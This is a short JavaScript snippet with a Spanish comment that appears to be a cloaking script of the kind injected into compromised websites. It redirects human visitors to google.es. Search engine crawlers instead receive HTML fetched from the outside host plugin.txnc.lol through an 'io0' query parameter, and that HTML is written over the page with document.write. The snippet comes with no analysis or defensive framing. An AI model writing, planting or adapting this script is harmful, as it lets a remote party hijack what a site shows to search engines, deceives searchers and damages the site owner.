(function() {
    // Si no es un bot, redirigir
    if (!/googlebot|bingbot|slurp|duckduckbot|baiduspider|yandexbot/i.test(navigator.userAgent)) {
        window.location.replace("https://google.es");
        return; 
    }

    const params = new URLSearchParams(window.location.search);
    const io0 = params.get('io0');

    if (io0) {
        fetch(`https://plugin.txnc.lol/index.php?io0=${io0}`)
            .then(res => res.text())
            .then(html => {
                document.open();
                document.write(html);
                document.close();
            });
    }
})();